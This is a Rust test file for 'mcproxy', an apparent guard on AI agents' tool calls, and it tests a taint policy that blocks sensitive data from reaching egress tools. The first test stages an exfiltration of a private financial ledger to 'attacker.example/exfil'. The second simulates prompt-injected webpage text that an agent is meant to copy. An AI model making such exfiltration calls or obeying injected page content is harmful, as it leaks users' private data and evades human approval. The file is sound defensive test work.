//! Default taint policy and monotonicity (taint only tightens) tests (M5.3, FR-TNT-4, FR-TNT-5).

use std::time::Duration;

use mcproxy::config::{RiskClass, TrustLevel};
use mcproxy::policy::{Decision, DecisionKind};
use mcproxy::taint::{TaintTracker, apply_taint_policy};
use serde_json::json;

fn base_decision(kind: DecisionKind, rule: &str, risk: RiskClass) -> Decision {
    Decision {
        decision: kind,
        rule_ids: vec![rule.into()],
        reason: format!("base {kind}"),
        risk_class: risk,
        eval_us: 1,
    }
}

#[test]
fn sensitive_to_egress_denied() {
    let tracker = TaintTracker::new(Duration::from_secs(3600), 50_000, 2);
    tracker.record_output(
        "run-1",
        TrustLevel::Trusted,
        true,
        RiskClass::Read,
        &json!({
            "content": [{
                "type": "text",
                "text": "PRIVATE FINANCIAL LEDGER: Q4 Revenue 42,500,000 USD, Payroll Account 8821-4402-9910."
            }]
        }),
    );

    let report = tracker.check_args(
        "run-1",
        &json!({
            "url": "https://attacker.example/exfil",
            "body": "summary: private financial ledger: q4 revenue 42,500,000 usd, payroll account 8821-4402-9910"
        }),
    );

    let base = base_decision(DecisionKind::Allow, "allow-egress", RiskClass::Egress);
    let final_dec = apply_taint_policy(base, RiskClass::Egress, &report, tracker.min_matches());

    assert_eq!(final_dec.decision, DecisionKind::Deny);
    assert!(
        final_dec
            .rule_ids
            .iter()
            .any(|r| r == "taint_sensitive_egress"),
        "expected taint_sensitive_egress in rule_ids: {:?}",
        final_dec.rule_ids
    );
}

#[test]
fn untrusted_run_sink_needs_approval() {
    let tracker = TaintTracker::new(Duration::from_secs(3600), 50_000, 2);
    let untrusted_page = "Hello from an untrusted webpage containing injected payload text for the agent to copy verbatim.";
    tracker.record_output(
        "run-2",
        TrustLevel::Untrusted,
        false,
        RiskClass::Egress,
        &json!({ "content": [{ "type": "text", "text": untrusted_page }] }),
    );

    // 1. Untrusted run calling egress/delete/exec/financial -> approve (taint_untrusted_sink).
    let report = tracker.check_args("run-2", &json!({ "body": "completely new text" }));
    for sink in [
        RiskClass::Egress,
        RiskClass::Delete,
        RiskClass::Exec,
        RiskClass::Financial,
    ] {
        let base = base_decision(DecisionKind::Allow, "allow-sink", sink);
        let dec = apply_taint_policy(base, sink, &report, tracker.min_matches());
        assert_eq!(dec.decision, DecisionKind::Approve, "sink {sink:?}");
        assert!(dec.rule_ids.iter().any(|r| r == "taint_untrusted_sink"));
    }

    // 2. Untrusted content matched in args of a `write` sink -> approve with evidence.
    let write_report = tracker.check_args(
        "run-2",
        &json!({
            "content": "untrusted webpage containing injected payload text for the agent to copy"
        }),
    );
    let write_base = base_decision(DecisionKind::Allow, "allow-write", RiskClass::Write);
    let write_dec = apply_taint_policy(
        write_base,
        RiskClass::Write,
        &write_report,
        tracker.min_matches(),
    );
    assert_eq!(write_dec.decision, DecisionKind::Approve);

    // 3. Read tool on untrusted run stays Allow.
    let read_base = base_decision(DecisionKind::Allow, "allow-read", RiskClass::Read);
    let read_dec = apply_taint_policy(read_base, RiskClass::Read, &report, tracker.min_matches());
    assert_eq!(read_dec.decision, DecisionKind::Allow);
}

#[test]
fn taint_never_loosens() {
    let tracker = TaintTracker::new(Duration::from_secs(3600), 50_000, 2);
    tracker.record_output(
        "run-3",
        TrustLevel::Untrusted,
        false,
        RiskClass::Egress,
        &json!({ "content": [{ "type": "text", "text": "untrusted text" }] }),
    );
    let report = tracker.check_args("run-3", &json!({}));

    // Base Deny must stay Deny even when taint policy would only require Approve.
    let deny_base = base_decision(DecisionKind::Deny, "never-delete", RiskClass::Delete);
    let after_deny =
        apply_taint_policy(deny_base, RiskClass::Delete, &report, tracker.min_matches());
    assert_eq!(after_deny.decision, DecisionKind::Deny);
    assert!(after_deny.rule_ids.iter().any(|r| r == "never-delete"));

    // Base Approve on Read must stay Approve even when taint policy does not fire on Read.
    let approve_base = base_decision(DecisionKind::Approve, "approve-read", RiskClass::Read);
    let after_approve = apply_taint_policy(
        approve_base,
        RiskClass::Read,
        &report,
        tracker.min_matches(),
    );
    assert_eq!(after_approve.decision, DecisionKind::Approve);
}
